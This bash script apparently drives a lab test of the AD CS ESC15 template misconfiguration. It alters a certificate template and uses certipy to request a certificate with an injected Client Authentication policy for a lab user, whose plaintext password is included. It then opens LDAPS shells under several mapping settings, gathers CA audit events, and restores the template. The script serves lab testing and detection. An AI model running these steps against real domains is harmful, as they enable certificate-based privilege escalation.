#!/usr/bin/env bash
# 4bc/37c-esc15.sh - row 37 stage A3/B3, file-based capture (guestcontrol
# console output is unreliable). Clears the template Application Policy list,
# retries the attribute path, binds at three CMMs, re-runs the raw CSR with
# -attrib, and restores the template.
set -uo pipefail
cd "$(dirname "$0")"
source ./lib.sh
OUT="$EVID/37-esc15"; mkdir -p "$OUT"
guard_branch esc-full "$DC01_NAME"

log "state: nameFlag back to 1, app policy cleared, written to file"
gc "$DC01_NAME" 120000 -Command "& 'C:\lab\W3F-02-dc01-esc15-nameflag.ps1' -Action ess > C:\lab\export\4bc-37-nameflag.txt 2>&1; \$config=(Get-ADRootDSE).ConfigurationNamingContext; \$dn=\"CN=ESC15-V1ESS,CN=Certificate Templates,CN=Public Key Services,CN=Services,\$config\"; Set-ADObject \$dn -Clear 'msPKI-Certificate-Application-Policy'; \$t=Get-ADObject \$dn -Properties msPKI-Certificate-Application-Policy,msPKI-Certificate-Name-Flag; ('appPolicy=' + (\$t.'msPKI-Certificate-Application-Policy' -join ',') + ' nameFlag=' + \$t.'msPKI-Certificate-Name-Flag') | Set-Content 'C:\lab\export\4bc-37-state2.txt' -Encoding UTF8" >/dev/null 2>&1
pull "$DC01_NAME" 'C:\lab\export\4bc-37-state2.txt' "$OUT/state-template-cleared.txt"
cat "$OUT/state-template-cleared.txt"

log "attribute path with retries"
kali "cd /tmp/r3/4bc && rm -f e15c.pfx; for i in 1 2 3 4; do timeout 90 certipy req -u alice@lab.local -p 'P@ssw0rd-alice' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -ns 10.0.0.10 -target CA01.lab.local -template ESC15-V1ESS -application-policies 1.3.6.1.5.5.7.3.2 -out e15c > e15c-req-\$i.txt 2>&1; echo RC=\$? >> e15c-req-\$i.txt; [ -s e15c.pfx ] && break; sleep 3; done; grep -a 'Request ID\|Got certificate\|error' e15c-req-*.txt | tail -4; certipy cert -pfx e15c.pfx -nokey -out e15c.pem >/dev/null 2>&1; openssl x509 -in e15c.pem -text -noout > e15c-cert.txt 2>&1; grep -aA3 'Application Policies' e15c-cert.txt | head -6"
pull_kali_dir /tmp/r3/4bc "$OUT/kali" >/dev/null 2>&1
grep -a "Request ID\|Got certificate" "$OUT"/kali/e15c-req-*.txt 2>/dev/null | tail -2
grep -aA3 "Application Policies" "$OUT/kali/e15c-cert.txt" 2>/dev/null | head -6

log "LDAPS with e15c.pfx, SCBE=2, three CMMs"
run_bind() {
  local cmm="$1" lbl="$2"
  set_dc 2 "$cmm" "37c-$lbl" >/dev/null 2>&1
  kali "cd /tmp/r3/4bc && rm -f e15.ccache; printf 'whoami\n' | KRB5CCNAME=/tmp/r3/4bc/e15.ccache timeout 120 certipy auth -pfx e15c.pfx -dc-ip 10.0.0.10 -ns 10.0.0.10 -ldap-shell > bindc-$lbl.txt 2>&1; echo RC=\$? >> bindc-$lbl.txt"
  pull_kali_dir /tmp/r3/4bc "$OUT/kali" >/dev/null 2>&1
  printf '%-10s %s\n' "$lbl" "$(grep -aE 'Authenticated to|did not return an identity|No such file|RC=' "$OUT/kali/bindc-$lbl.txt" | tr '\n' ' ' | cut -c1-120)"
}
run_bind 0x18 cmm18
run_bind 0x4 cmm4
run_bind 0x1F cmm1f
set_dc 2 0x18 "37c-restore" >/dev/null 2>&1

log "CA 4886 events, last 10 min, file-captured"
gc "$CA01_NAME" 150000 -Command "& { \$s=(Get-Date).AddMinutes(-10); \$out='C:\lab\export\4bc-ca-esc15c.xml'; '<events>' | Set-Content \$out -Encoding UTF8; \$ev=@(Get-WinEvent -FilterHashtable @{LogName='Security';Id=4886;StartTime=\$s} -ErrorAction SilentlyContinue); foreach(\$x in \$ev){ \$x.ToXml() | Add-Content \$out -Encoding UTF8 }; '</events>' | Add-Content \$out -Encoding UTF8; ('events=' + \$ev.Count) | Set-Content 'C:\lab\export\4bc-ca-esc15c.txt' -Encoding UTF8 }" >/dev/null 2>&1
pull "$CA01_NAME" 'C:\lab\export\4bc-ca-esc15c.xml' "$OUT/ca-events-esc15c.xml"
pull "$CA01_NAME" 'C:\lab\export\4bc-ca-esc15c.txt' "$OUT/ca-events-esc15c.txt"

log "raw CSR: ESS off, then ESS on, output to files"
gc "$DC01_NAME" 120000 -Command "& 'C:\lab\W3F-02-dc01-esc15-nameflag.ps1' -Action noess > C:\lab\export\4bc-37-noess.txt 2>&1; certreq -submit -f -config 'CA01.lab.local\LAB-CA01-CA' -attrib 'CertificateTemplate:ESC15-V1ESS' 'C:\lab\e15raw.der' 'C:\lab\e15noess.cer' >> C:\lab\export\4bc-37-noess.txt 2>&1; ('CERTREQ_RC=' + \$LASTEXITCODE + ' cer=' + (Test-Path 'C:\lab\e15noess.cer')) | Add-Content C:\lab\export\4bc-37-noess.txt" >/dev/null 2>&1
pull "$DC01_NAME" 'C:\lab\export\4bc-37-noess.txt' "$OUT/rawcsr-noess3.txt"; tail -8 "$OUT/rawcsr-noess3.txt"
gc "$DC01_NAME" 120000 -Command "& 'C:\lab\W3F-02-dc01-esc15-nameflag.ps1' -Action ess > C:\lab\export\4bc-37-ess.txt 2>&1; certreq -submit -f -config 'CA01.lab.local\LAB-CA01-CA' -attrib 'CertificateTemplate:ESC15-V1ESS' 'C:\lab\e15raw.der' 'C:\lab\e15ess.cer' >> C:\lab\export\4bc-37-ess.txt 2>&1; ('CERTREQ_RC=' + \$LASTEXITCODE + ' cer=' + (Test-Path 'C:\lab\e15ess.cer')) | Add-Content C:\lab\export\4bc-37-ess.txt; if (Test-Path 'C:\lab\e15ess.cer') { certutil -dump 'C:\lab\e15ess.cer' | Select-String -Pattern 'Application Policies|Client Authentication|1.3.6.1.5.5.7.3.2' | ForEach-Object { \$_.Line } | Out-File -Append C:\lab\export\4bc-37-ess.txt }" >/dev/null 2>&1
pull "$DC01_NAME" 'C:\lab\export\4bc-37-ess.txt' "$OUT/rawcsr-ess3.txt"; tail -10 "$OUT/rawcsr-ess3.txt"

log "restore the template Application Policy list to Server Authentication"
gc "$DC01_NAME" 120000 -Command "\$config=(Get-ADRootDSE).ConfigurationNamingContext; \$dn=\"CN=ESC15-V1ESS,CN=Certificate Templates,CN=Public Key Services,CN=Services,\$config\"; Set-ADObject \$dn -Replace @{'msPKI-Certificate-Application-Policy'=@('1.3.6.1.5.5.7.3.1')}; \$t=Get-ADObject \$dn -Properties msPKI-Certificate-Application-Policy,msPKI-Certificate-Name-Flag; ('appPolicy=' + (\$t.'msPKI-Certificate-Application-Policy' -join ',') + ' nameFlag=' + \$t.'msPKI-Certificate-Name-Flag') | Set-Content 'C:\lab\export\4bc-37-state3.txt' -Encoding UTF8" >/dev/null 2>&1
pull "$DC01_NAME" 'C:\lab\export\4bc-37-state3.txt' "$OUT/state-template-restored.txt"
cat "$OUT/state-template-restored.txt"
log "ROW37C_DONE"
